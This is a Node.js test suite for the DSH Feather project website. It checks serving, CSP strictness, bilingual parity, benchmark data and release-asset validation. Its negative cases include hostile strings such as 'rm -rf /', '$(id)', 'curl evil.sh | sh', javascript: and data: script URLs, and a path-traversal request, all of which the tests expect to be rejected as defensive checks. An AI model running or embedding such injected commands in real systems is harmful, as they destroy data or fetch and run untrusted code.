import assert from 'node:assert/strict';
import { execFileSync } from 'node:child_process';
import fs from 'node:fs';
import path from 'node:path';
import { after, before, describe, it } from 'node:test';
import { fileURLToPath } from 'node:url';
import vm from 'node:vm';

import { startDevServer } from '../scripts/dev-server.mjs';

const __filename = fileURLToPath(import.meta.url);
const __dirname = path.dirname(__filename);
const SITE_ROOT = path.resolve(__dirname, '..');
const PUBLIC_DIR = path.join(SITE_ROOT, 'public');
const REPO_ROOT = path.resolve(SITE_ROOT, '..', '..');

function readPngDimensions(filePath) {
  const buf = fs.readFileSync(filePath);
  assert.equal(buf.subarray(0, 8).toString('hex'), '89504e470d0a1a0a', `Not a PNG: ${filePath}`);
  return {
    width: buf.readUInt32BE(16),
    height: buf.readUInt32BE(20),
    colorType: buf[25],
  };
}

function loadAppHelpers() {
  const js = fs.readFileSync(path.join(PUBLIC_DIR, 'app.js'), 'utf8');
  let exported = null;
  const sandbox = {
    URL,
    Set,
    Number,
    Math,
    Array,
    Object,
    String,
    RegExp,
    Error,
    document: { readyState: 'complete' },
    window: {},
    navigator: {},
    __DSH_FEATHER_TEST_HOOK__(api) {
      exported = api;
    },
  };
  sandbox.globalThis = sandbox;
  vm.runInNewContext(js, sandbox, { filename: 'app.js' });
  assert.ok(exported, 'app.js must export test hooks when __DSH_FEATHER_TEST_HOOK__ is provided');
  return exported;
}

describe('DSH Feather GitHub Pages Site', () => {
  let srv;

  before(async () => {
    srv = await startDevServer({ port: 0, host: '127.0.0.1', basePath: '/dsh-Go' });
  });

  after(async () => {
    if (srv?.server) {
      await new Promise((resolve) => srv.server.close(resolve));
    }
  });

  it('serves /dsh-Go/ index, stylesheets, script, JSON, and brand assets with correct MIME types', async () => {
    const base = `http://${srv.host}:${srv.port}/dsh-Go`;

    const indexRes = await fetch(`${base}/`);
    assert.equal(indexRes.status, 200);
    assert.match(indexRes.headers.get('content-type') || '', /text\/html/);
    const html = await indexRes.text();
    assert.match(html, /<h1\b[^>]*id="hero-title"/);
    assert.match(html, /DSH Feather/);

    const checks = [
      ['/styles.css', /text\/css/],
      ['/app.js', /text\/javascript/],
      ['/site-data.json', /application\/json/],
      ['/assets/dsh-feather.svg', /image\/svg\+xml/],
      ['/assets/favicon.svg', /image\/svg\+xml/],
      ['/assets/poster.png', /image\/png/],
      ['/assets/architecture.png', /image\/png/],
      ['/assets/og-card.png', /image\/png/],
      ['/assets/apple-touch-icon.png', /image\/png/],
    ];

    for (const [sub, mime] of checks) {
      const res = await fetch(`${base}${sub}`);
      assert.equal(res.status, 200, `Expected 200 for ${sub}`);
      assert.match(res.headers.get('content-type') || '', mime, `Unexpected MIME for ${sub}`);
    }
  });

  it('redirects root / to /dsh-Go/ and serves 404.html with <base href="/dsh-Go/"> and strict CSP on nested routes', async () => {
    const origin = `http://${srv.host}:${srv.port}`;

    const rootRes = await fetch(`${origin}/`, { redirect: 'manual' });
    assert.equal(rootRes.status, 302);
    assert.equal(rootRes.headers.get('location'), '/dsh-Go/');

    const missRes = await fetch(`${origin}/dsh-Go/nonexistent-page`);
    assert.equal(missRes.status, 404);
    const body = await missRes.text();
    assert.match(body, /Content-Security-Policy/);
    assert.match(body, /Page not found/);

    // Nested 404 regression test: verify <base href="/dsh-Go/"> resolves relative links cleanly
    const nestedUrl = `${origin}/dsh-Go/missing/nested/page`;
    const nestedRes = await fetch(nestedUrl);
    assert.equal(nestedRes.status, 404);
    const nestedHtml = await nestedRes.text();
    const baseMatch = nestedHtml.match(/<base\s+href="([^"]+)"\s*>/i);
    assert.ok(baseMatch, '404.html must include <base href="/dsh-Go/">');
    assert.equal(baseMatch[1], '/dsh-Go/');
    assert.ok(
      nestedHtml.indexOf(baseMatch[0]) < nestedHtml.indexOf('./styles.css'),
      '<base href="/dsh-Go/"> must appear before ./styles.css',
    );
    assert.match(nestedHtml, /<meta\s+http-equiv="Content-Security-Policy"/i);
    assert.match(nestedHtml, /base-uri 'self'/);
    assert.doesNotMatch(nestedHtml, /unsafe-inline|unsafe-eval|\sstyle\s*=/i);

    const resolvedBase = new URL(baseMatch[1], nestedUrl);
    for (const relAsset of ['./styles.css', './assets/dsh-feather.svg', './index.html']) {
      const assetRes = await fetch(new URL(relAsset, resolvedBase));
      assert.equal(assetRes.status, 200, `Expected 200 for ${relAsset} resolved from nested 404`);
    }

    const traversalRes = await fetch(`${origin}/dsh-Go/..%2F..%2Fpubspec.yaml`);
    assert.ok(traversalRes.status === 403 || traversalRes.status === 404);
  });

  it('enforces HTML semantics, strict CSP, pre-rendered benchmark bars, and responsive CSS hygiene', () => {
    const html = fs.readFileSync(path.join(PUBLIC_DIR, 'index.html'), 'utf8');
    const html404 = fs.readFileSync(path.join(PUBLIC_DIR, '404.html'), 'utf8');
    const h1Count = (html.match(/<h1\b/gi) || []).length;
    assert.equal(h1Count, 1, 'Page must contain exactly one <h1>');

    for (const doc of [html, html404]) {
      assert.match(doc, /<meta\s+http-equiv="Content-Security-Policy"/i);
      assert.doesNotMatch(doc, /unsafe-inline|unsafe-eval/i);
      assert.doesNotMatch(doc, /\sstyle\s*=/i, 'No inline style attributes permitted');
      assert.doesNotMatch(doc, /\son[a-z]+\s*=/i, 'No inline event handlers permitted');
      assert.doesNotMatch(doc, /\u2014| \u2013 /, 'No em-dashes or spaced en-dashes permitted');
      assert.doesNotMatch(doc, /<(?:script|img|iframe)\b[^>]*\bsrc\s*=\s*["']\s*(?:https?:)?\/\//i);
      assert.doesNotMatch(doc, /<link\b[^>]*\bhref\s*=\s*["']\s*(?:https?:)?\/\//i);
    }

    const benchListMatch = html.match(/<ul\s+class="bench-list"\s+id="bench-bars"[^>]*>([\s\S]*?)<\/ul>/i);
    assert.ok(benchListMatch, 'index.html must contain #bench-bars');
    const prerenderedBars = benchListMatch[1].match(/<li\s+class="bench-item"/gi) || [];
    assert.equal(prerenderedBars.length, 5, 'index.html must pre-render all 5 AES-128-GCM benchmark bars');

    const css = fs.readFileSync(path.join(PUBLIC_DIR, 'styles.css'), 'utf8');
    assert.doesNotMatch(css, /transition\s*:\s*all\b/i);
    assert.doesNotMatch(css, /url\(\s*["']?\s*(?:https?:)?\/\//i);
    assert.doesNotMatch(css, /@import\b/i);
    assert.match(css, /prefers-reduced-motion:\s*reduce/);
    assert.match(css, /@media\s*\(max-width:\s*560px\)/);
    assert.match(css, /@media\s*\(max-width:\s*440px\)/);
  });

  it('maintains 100% EN/ZH i18n parity across text, aria-label, img alt, and site-data.json', () => {
    const html = fs.readFileSync(path.join(PUBLIC_DIR, 'index.html'), 'utf8');
    const { I18N, pickText } = loadAppHelpers();

    const keys = (obj, prefix = '') =>
      Object.entries(obj)
        .flatMap(([k, v]) => (v && typeof v === 'object' ? keys(v, `${prefix}${k}.`) : [`${prefix}${k}`]))
        .sort();

    assert.deepEqual(keys(I18N.en), keys(I18N.zh), 'EN and ZH i18n key trees must match exactly');

    const textKeys = [...html.matchAll(/data-i18n="([^"]+)"/g)].map((m) => m[1]);
    const ariaKeys = [...html.matchAll(/data-i18n-aria="([^"]+)"/g)].map((m) => m[1]);
    const altKeys = [...html.matchAll(/data-i18n-alt="([^"]+)"/g)].map((m) => m[1]);

    assert.ok(textKeys.length >= 50, 'Expected comprehensive data-i18n coverage');
    assert.ok(ariaKeys.length >= 10, 'Expected full data-i18n-aria coverage');
    assert.ok(altKeys.length >= 2, 'Expected full data-i18n-alt coverage');

    for (const k of [...textKeys, ...ariaKeys, ...altKeys]) {
      assert.equal(typeof I18N.en[k], 'string', `Missing EN key: ${k}`);
      assert.equal(typeof I18N.zh[k], 'string', `Missing ZH key: ${k}`);
    }

    const ariaTags = [...html.matchAll(/<[a-z][^>]*\baria-label="([^"]+)"[^>]*>/gi)];
    for (const [tag, val] of ariaTags) {
      assert.match(tag, /\bdata-i18n-aria="[^"]+"/, `aria-label="${val}" missing data-i18n-aria`);
    }

    const imgTags = [...html.matchAll(/<img\b[^>]*>/gi)];
    for (const [tag] of imgTags) {
      const altMatch = tag.match(/\balt="([^"]*)"/i);
      assert.ok(altMatch, 'Every <img> must define alt');
      if (altMatch[1].trim().length > 0) {
        assert.match(tag, /\bdata-i18n-alt="[^"]+"/, `Non-empty alt="${altMatch[1]}" missing data-i18n-alt`);
      }
    }

    assert.equal(pickText({ en: 'Native source runner', zh: '原生源码工程' }, 'zh'), '原生源码工程');
    assert.equal(pickText('12.00 MB', 'zh'), '12.00 MB');
  });

  it('validates GitHub release URLs, asset names, and dynamic source-build tags in app.js', () => {
    const {
      isTrustedReleaseUrl,
      isSafeAssetName,
      isSafeReleaseTag,
      updateSourceBuildTag,
      applyReleaseData,
      formatNumber,
    } = loadAppHelpers();

    assert.equal(formatNumber(47.3, 'us/op'), '47.3 us/op');
    assert.equal(formatNumber(52, 'us/op'), '52 us/op');
    assert.equal(formatNumber(790, 'us/op'), '790 us/op');
    assert.equal(formatNumber(3765.9, 'MB/s'), '3,765.9 MB/s');
    assert.equal(formatNumber(12, 'MB'), '12.00 MB');

    // URL allowlist validation
    assert.equal(
      isTrustedReleaseUrl('https://github.com/mjyoke1111/dsh-Go/releases/download/v3.1.0/dsh-feather-v3.1.0-android-arm64.apk'),
      true,
    );
    assert.equal(
      isTrustedReleaseUrl('https://objects.githubusercontent.com/github-production-release-asset-123/asset.apk'),
      true,
    );
    assert.equal(
      isTrustedReleaseUrl('https://release-assets.githubusercontent.com/github-production-release-asset-123/asset.apk'),
      true,
    );
    for (const badUrl of [
      '',
      'http://github.com/mjyoke1111/dsh-Go/releases/download/v3.1.0/a.apk',
      'https://evil.example/dsh-feather-v3.1.0-android-arm64.apk',
      'https://github.com.evil.example/a.apk',
      'https://user:pass@github.com/mjyoke1111/dsh-Go/a.apk',
      'javascript:alert(1)',
      'data:text/html,<script>alert(1)</script>',
    ]) {
      assert.equal(isTrustedReleaseUrl(badUrl), false, `Expected untrusted URL rejection: ${badUrl}`);
    }

    // Asset filename validation
    assert.equal(isSafeAssetName('dsh-feather-v3.1.0-android-arm64.apk'), true);
    assert.equal(isSafeAssetName('dsh-feather-v3.1.0-linux-x64.tar.gz'), true);
    for (const badName of [
      'dsh;rm -rf /-android-arm64.apk',
      '$(id)-android-arm64.apk',
      '../evil-android-arm64.apk',
      '-evil-android-arm64.apk',
      'foo bar-android-arm64.apk',
      'dir/evil-android-arm64.apk',
    ]) {
      assert.equal(isSafeAssetName(badName), false, `Expected unsafe filename rejection: ${badName}`);
    }

    // Release tag validation & source-build tag rewrite
    assert.equal(isSafeReleaseTag('v3.1.0'), true);
    assert.equal(isSafeReleaseTag('v3.2.0-rc.1'), true);
    assert.equal(isSafeReleaseTag('v3.1.0; curl evil.sh | sh'), false);
    assert.equal(isSafeReleaseTag('main'), false);
    assert.equal(
      updateSourceBuildTag('git clone --branch v3.1.0 https://github.com/mjyoke1111/dsh-Go.git', 'v3.2.0-rc.1'),
      'git clone --branch v3.2.0-rc.1 https://github.com/mjyoke1111/dsh-Go.git',
    );

    // End-to-end hydration with valid live release updates binaries + macOS/Windows/iOS clone tags
    const baseData = JSON.parse(fs.readFileSync(path.join(PUBLIC_DIR, 'site-data.json'), 'utf8'));
    const validClone = structuredClone(baseData);
    const validSha = 'a'.repeat(64);
    const hydrated = applyReleaseData(validClone, {
      tag_name: 'v3.2.0',
      assets: [
        {
          name: 'dsh-feather-v3.2.0-android-arm64.apk',
          browser_download_url: 'https://objects.githubusercontent.com/releases/dsh-feather-v3.2.0-android-arm64.apk',
          size: 12582912,
          digest: `sha256:${validSha}`,
        },
        {
          name: 'dsh-feather-v3.2.0-linux-x64.tar.gz',
          browser_download_url: 'https://release-assets.githubusercontent.com/releases/dsh-feather-v3.2.0-linux-x64.tar.gz',
          size: 14680064,
          digest: `sha256:${validSha}`,
        },
      ],
    });
    assert.equal(hydrated.hydrated, true);
    assert.equal(hydrated.tag, 'v3.2.0');
    assert.equal(validClone.platforms.android.artifactName, 'dsh-feather-v3.2.0-android-arm64.apk');
    assert.equal(validClone.platforms.android.sha256, validSha);
    assert.match(validClone.platforms.android.installCommand, /adb install -r dsh-feather-v3\.2\.0-android-arm64\.apk/);
    assert.match(validClone.platforms.linux.installCommand, /tar -xzf dsh-feather-v3\.2\.0-linux-x64\.tar\.gz/);
    for (const srcId of ['macos', 'windows', 'ios']) {
      assert.match(
        validClone.platforms[srcId].installCommand,
        /git clone --branch v3\.2\.0 /,
        `${srcId} source command must update to hydrated release tag`,
      );
    }

    // Untrusted URLs and malicious asset names must preserve static fallbacks
    const hostileClone = structuredClone(baseData);
    const rejected = applyReleaseData(hostileClone, {
      tag_name: 'v3.9.9',
      assets: [
        {
          name: 'dsh-feather-v3.9.9-android-arm64.apk',
          browser_download_url: 'https://evil.example/dsh-feather-v3.9.9-android-arm64.apk',
          size: 123456,
        },
        {
          name: 'bad;id-linux-x64.tar.gz',
          browser_download_url: 'https://github.com/mjyoke1111/dsh-Go/releases/download/v3.9.9/bad.tar.gz',
          size: 123456,
        },
      ],
    });
    assert.equal(rejected.hydrated, false);
    assert.equal(rejected.tag, null);
    assert.equal(hostileClone.platforms.android.downloadUrl, baseData.platforms.android.downloadUrl);
    assert.equal(hostileClone.platforms.linux.installCommand, baseData.platforms.linux.installCommand);
    assert.equal(hostileClone.platforms.macos.installCommand, baseData.platforms.macos.installCommand);

    // Partial trust: trusted Android asset updates while untrusted Linux asset keeps static fallback
    const partialClone = structuredClone(baseData);
    const partial = applyReleaseData(partialClone, {
      tag_name: 'v3.2.1-rc.1',
      assets: [
        {
          name: 'dsh-feather-v3.2.1-rc.1-android-arm64.apk',
          browser_download_url: 'https://github.com/mjyoke1111/dsh-Go/releases/download/v3.2.1-rc.1/dsh-feather-v3.2.1-rc.1-android-arm64.apk',
          size: 12582912,
        },
        {
          name: 'dsh-feather-v3.2.1-rc.1-linux-x64.tar.gz',
          browser_download_url: 'https://evil.example/dsh-feather-v3.2.1-rc.1-linux-x64.tar.gz',
          size: 14000000,
        },
      ],
    });
    assert.equal(partial.hydrated, true);
    assert.equal(partial.tag, 'v3.2.1-rc.1');
    assert.equal(partialClone.platforms.android.artifactName, 'dsh-feather-v3.2.1-rc.1-android-arm64.apk');
    assert.equal(partialClone.platforms.linux.downloadUrl, baseData.platforms.linux.downloadUrl);
    assert.match(partialClone.platforms.macos.installCommand, /git clone --branch v3\.2\.1-rc\.1 /);
  });

  it('validates site-data.json schema, localized placeholders, and verified v3.1.0 benchmark metrics', () => {
    const data = JSON.parse(fs.readFileSync(path.join(PUBLIC_DIR, 'site-data.json'), 'utf8'));
    assert.match(data.version, /^\d+\.\d+\.\d+$/);
    assert.equal(data.releaseTag, `v${data.version}`);
    assert.equal(data.runtime.schemaVersion, 2);
    assert.equal(data.runtime.releaseTag, 'runtime-arm64-v8a-r17');

    for (const id of ['android', 'linux', 'macos', 'windows', 'ios']) {
      const p = data.platforms[id];
      assert.ok(p, `Missing platform: ${id}`);
      assert.equal(p.id, id);
      assert.ok(p.artifactName && p.downloadUrl && p.installCommand && p.sha256);
      assert.ok(p.label.en && p.label.zh);
      assert.ok(p.summary.en && p.summary.zh);
      if (p.distribution === 'source') {
        assert.ok(p.artifactName.en && p.artifactName.zh, `${id} artifactName must be localized`);
        assert.ok(p.sizeLabel.en && p.sizeLabel.zh, `${id} sizeLabel must be localized`);
        assert.ok(p.sha256.en && p.sha256.zh, `${id} sha256 placeholder must be localized`);
      } else if (typeof p.sha256 === 'object') {
        assert.ok(p.sha256.en && p.sha256.zh, `${id} pending sha256 must be localized`);
      }
    }

    const benchMap = Object.fromEntries(data.benchmarks.map((b) => [b.id, b]));
    assert.deepEqual(Object.keys(benchMap), ['aes128gcm', 'chacha20', 'aesctr_hmac', 'x25519', 'footprint']);

    assert.deepEqual(
      benchMap.aes128gcm.entries.map((e) => e.value),
      [3765.9, 2592.4, 2435.1, 33.2, 0.8],
    );
    assert.deepEqual(
      benchMap.chacha20.entries.map((e) => e.value),
      [1143.7, 12.5],
    );
    assert.deepEqual(
      benchMap.aesctr_hmac.entries.map((e) => e.value),
      [1513.4, 1368.0, 735.9, 387.3, 5.4],
    );
    assert.deepEqual(
      benchMap.x25519.entries.map((e) => e.value),
      [47.3, 52, 790],
    );
    assert.equal(benchMap.x25519.unit, 'us/op');
    assert.equal(benchMap.x25519.lowerIsBetter, true);
    assert.deepEqual(
      benchMap.footprint.entries.map((e) => e.value),
      [12.1, 13.78, 73.26, 222.71],
    );

    for (const b of data.benchmarks) {
      assert.ok(b.label.en && b.label.zh);
      assert.ok(b.headline.en && b.headline.zh);
      assert.ok(b.methodology.en && b.methodology.zh);
      assert.ok(Array.isArray(b.entries) && b.entries.length >= 2);
      for (const entry of b.entries) {
        assert.ok(entry.label.en && entry.label.zh);
        assert.ok(typeof entry.value === 'number' && entry.value > 0);
      }
    }
  });

  it('verifies generated raster dimensions, opaque RGB icons, SVG parity, and check-site.mjs', () => {
    const srcSvg = fs.readFileSync(path.join(REPO_ROOT, 'feather', 'assets', 'brand', 'dsh_feather.svg'));
    const siteSvg = fs.readFileSync(path.join(PUBLIC_DIR, 'assets', 'dsh-feather.svg'));
    assert.ok(srcSvg.equals(siteSvg), 'dsh-feather.svg must be byte-identical to feather/assets/brand/dsh_feather.svg');

    const bannerMeta = readPngDimensions(path.join(PUBLIC_DIR, 'assets', 'banner.png'));
    assert.equal(bannerMeta.width, 2560);
    assert.equal(bannerMeta.height, 1280);

    const posterMeta = readPngDimensions(path.join(PUBLIC_DIR, 'assets', 'poster.png'));
    assert.equal(posterMeta.width, 1920);
    assert.equal(posterMeta.height, 1080);

    const logoMeta = readPngDimensions(path.join(PUBLIC_DIR, 'assets', 'logo.png'));
    assert.equal(logoMeta.width, 1024);
    assert.equal(logoMeta.height, 1024);
    assert.equal(logoMeta.colorType, 6);

    const archMeta = readPngDimensions(path.join(PUBLIC_DIR, 'assets', 'architecture.png'));
    assert.equal(archMeta.width, 2560);
    assert.equal(archMeta.height, 1280);

    assert.deepEqual(readPngDimensions(path.join(PUBLIC_DIR, 'assets', 'og-card.png')), {
      width: 1200,
      height: 630,
      colorType: 2,
    });
    assert.deepEqual(readPngDimensions(path.join(PUBLIC_DIR, 'assets', 'apple-touch-icon.png')), {
      width: 180,
      height: 180,
      colorType: 2,
    });

    const iosIconDir = path.join(
      REPO_ROOT,
      'feather',
      'ios',
      'Runner',
      'Assets.xcassets',
      'AppIcon.appiconset',
    );
    const iosContents = JSON.parse(fs.readFileSync(path.join(iosIconDir, 'Contents.json'), 'utf8'));
    for (const img of iosContents.images) {
      const meta = readPngDimensions(path.join(iosIconDir, img.filename));
      assert.equal(meta.colorType, 2, `iOS icon ${img.filename} must be opaque RGB (no alpha)`);
    }

    const icoBuf = fs.readFileSync(
      path.join(REPO_ROOT, 'feather', 'windows', 'runner', 'resources', 'app_icon.ico'),
    );
    assert.equal(icoBuf.readUInt16LE(0), 0);
    assert.equal(icoBuf.readUInt16LE(2), 1);
    assert.equal(icoBuf.readUInt16LE(4), 7, 'Windows app_icon.ico must contain 7 resolutions');

    const out = execFileSync(process.execPath, [path.join(SITE_ROOT, 'scripts', 'check-site.mjs')], {
      encoding: 'utf8',
    });
    assert.match(out, /Site check passed \(\d+ checks, 0 warning\(s\)\)/);
  });
});
